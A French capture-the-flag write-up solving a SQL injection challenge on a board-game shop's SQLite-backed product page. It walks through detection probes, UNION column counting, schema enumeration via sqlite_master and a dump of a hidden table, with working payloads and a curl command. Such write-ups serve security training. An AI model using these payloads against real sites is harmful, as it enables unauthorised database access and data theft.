---
title: "Boxed — injection SQL UNION sur SQLite"
category: "Web"
difficulty: "Easy"
ctf: "HackTheWeb 2026"
competition: hacktheweb-2026
date: 2026-12-05
points: 100
tags:
  - sqli
  - sqlite
  - union
  - webverselabs
summary: "Le paramètre id d'une page produit est concaténé sans quotes dans une requête SQLite : injection UNION, énumération du schéma et dump d'une table cachée internal_skus qui contient le secret."
lang: fr
---

*HackTheWeb CTF 2026 (WebverseLabs × Peshawar Pentesters) — write-up individuel, joué sous le pseudo **r0r0**. Flags volontairement masqués (`WEBVERSE{REDACTED}`).*

## Briefing

> **Guildhall Games** is a friendly local board-game shop. Every game has its own product page, pulled up by an item number in the URL. **That lookup trusts the number more than it should.** Find what they haven't announced yet.

L'indice (« trusts the number more than it should ») pointe vers le paramètre `id` : une valeur numérique utilisée telle quelle dans une requête SQL = **injection SQL**.

## Recon

- Backend **PHP**, pages produit : `/game.php?id=N`.
- La boutique liste 10 titres (ids 1–10). L'énumération directe des ids (0, 11, 50, 100…) ne révèle **aucun** produit caché : ce n'est pas un simple IDOR séquentiel.

### Détection de l'injection

```
id=1            -> "Brass: Birmingham"
id=1 AND 1=2    -> (vide)       # la condition casse le résultat
id=0 OR 1=1     -> "Brass: ..." # un booléen vrai renvoie une ligne
```

Injection numérique confirmée (pas de quotes autour de `id`).

### Fingerprint et colonnes

```
1 ORDER BY 6    -> OK
-1 UNION SELECT 1,2,3,4,5,6,7 -> le <h1> affiche "2"
-1 UNION SELECT 1,sqlite_version(),3,4,5,6,7  -> 3.46.1
```

**7 colonnes**, la **colonne 2** est reflétée dans le `<h1>`, SGBD = **SQLite 3.46.1**.

> Piège SQLite : un littéral `0x...` est interprété comme **entier**, pas comme blob hex. Utiliser des quotes simples (`'table'`) ou `char()` pour les chaînes.

### Énumération du schéma

```sql
-1 UNION SELECT 1,group_concat(name,','),3,4,5,6,7
   FROM sqlite_master WHERE type='table'
-- => games, internal_skus
```

La table `games` n'a pas de colonne « published » : le contenu non annoncé vit dans **`internal_skus`**.

## Exploitation

Dump de la table cachée via l'UNION :

```sql
-1 UNION SELECT 1,
   group_concat(id||':'||codename||'='||sku, char(10)),
   3,4,5,6,7 FROM internal_skus
```

Résultat :

```
1:vendor-portal-key=WEBVERSE{REDACTED}
```

Requête curl type :

```bash
curl -sk --get 'https://<host>/game.php' \
  --data-urlencode "id=-1 UNION SELECT 1,sku,3,4,5,6,7 FROM internal_skus"
```

## Récapitulatif

**Chaîne :** `id` de `/game.php?id=N` concaténé sans quotes → **SQLi numérique** → UNION à 7 colonnes (col. 2 reflétée dans le `<h1>`) → énumération `sqlite_master` → table cachée `internal_skus` → dump de la colonne `sku` → flag.
